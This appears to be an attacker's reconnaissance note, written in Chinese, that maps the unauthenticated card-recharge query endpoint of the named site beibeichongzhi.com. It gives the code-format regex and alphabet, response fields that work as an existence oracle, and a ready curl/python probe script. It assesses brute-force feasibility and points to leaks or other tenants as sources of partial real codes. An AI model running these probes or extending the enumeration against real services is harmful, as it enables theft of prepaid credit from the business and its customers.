# beibeichongzhi.com 代 card-recharge 格式门分化：23 字母表连字符形态（与 hwaitool.net 旧代相反）

## 一、为什么单独记这条
既有弹药 `hwaitool-card-recharge-query-zeroauth-cdk-batch-oracle` 记录的旧代行为是「只认 24 位裸字母数字，带连字符形态一律 invalid」。
在 beibeichongzhi.com（与 hwaitool.net 同代码系、不同 deployment）上实测**完全相反**：
带连字符的 `BB-<套餐>-XXXX-XXXX-XXXX` 形态可直接进库比对，而 24 位裸字母数字被判 invalid。
按旧代口径生成码 = 100% 白跑。换目标时先用下面的单发探针校准，不要照抄旧结论。

## 二、格式门实测规格（beibeichongzhi.com, 2026-11-12）
```
^BB-(CREDIT250|CREDIT500|CREDIT1000|CREDIT2500|PLUS|PRO5X|PRO20X|PRO20R|PROMAX)-[A-HJ-KM-NP-Z]{4}-[A-HJ-KM-NP-Z]{4}-[A-HJ-KM-NP-Z]{4}$
```
- 尾段字符集 = Crockford Base32 风格 **23 字母表**：`ABCDEFGHJKMNPQRSTUVWXYZ`，实测排除 `I` `L` `O`。
- 数字 `0-9` 在尾段被判 invalid；连字符分段必须恰好 3 段 ×4 位。
- 前缀须为 x-bb-card-formats 公布的九种之一；缺前缀的 `AAAA-BBBB-CCCC-DDDD` invalid。

## 三、判据（HTTP 恒 200，读 fields 不看 status code）
| 响应字段 | 含义 |
|---|---|
| `results[].status=invalid` + `message=卡密格式不正确` + `summary.invalid=1` | 格式门拒（与库无关，不能据此判断存在性） |
| `results[].status=not_found` + `message=未找到该卡密` + `summary.missing=1` | **已过格式门**，进入库比对，库中无此码 |
| `status=unused` / `used` + `summary.exists>0` | 命中真实码 |
注意：本代状态值用 `not_found`（旧代弹药里写的是 `missing`），计数 key 仍叫 `missing`。别拿 status 字符串硬匹配旧文档。

## 四、校准探针（3 发定型，串行 ≥2s）
```bash
H='https://beibeichongzhi.com'
# ① 字母表探针：一发把 26 字母各投 1 条，一次看清 reject 集
python3 -c "
import json
L=list('ABCDEFGHIJKLMNOPQRSTUVWXYZ')
print(json.dumps({'cdks':'\n'.join(f'BB-PLUS-{c*4}-{c*4}-{c*4}' for c in L)}))" > /tmp/b.json
curl -sk --noproxy '*' -X POST "$H/api/card-recharge/query" \
  -H 'Content-Type: application/json' -H "Origin: $H" -H "Referer: $H/chong/redeem" \
  --data @/tmp/b.json | python3 -c "
import sys,json;d=json.load(sys.stdin)
ok=[r['cdk'].split('-')[2][0] for r in d['results'] if r['status']!='invalid']
bad=[r['cdk'].split('-')[2][0] for r in d['results'] if r['status']=='invalid']
print('PASS:',''.join(sorted(set(ok))));print('REJECT:',''.join(sorted(set(bad))))"
# ② 前缀探针：九前缀各投 1 条合规尾段，确认全部启用
# ③ 数字探针：BB-PLUS-0123-4567-89AB 应 invalid，确认数字被拒
```

## 五、stock 面的边界（别指望它做套餐对照）
`GET /api/card-recharge/stock` → `{"count":"18","data":{"available":18,"total":18},"success":true}`（64B）
- 只有**全局**聚合，无套餐维度。实测 `?plan=` `?product=` `?prefix=` `?type=`（值 BB-PLUS / plus）四种参数名，响应字节级完全一致，参数被忽略。
- 可作全局库存监控基线（本次观测到 available 从同任务更早的 14 增至 18），不能做「按套餐」交叉对照。

## 六、定向库存测绘可行性：否（数学判据）
码空间 = 23^12 ≈ 2.19×10^16。单请求最多 100 张（前端自述），撞中在库单张概率 < 5×10^-15。
36 发合成假码全部 not_found，exists 恒 0。
⇒ 纯合成码无法完成「按套餐定向读存量」。要产出该证据，必须先掌握真实码的前缀+部分字符（泄露面/回显/其它租户），再用 query 定向验证。

## 七、边界
仅投自造不存在码；未提交真实凭证、未调 redeem 写面、未做凭据强度验证。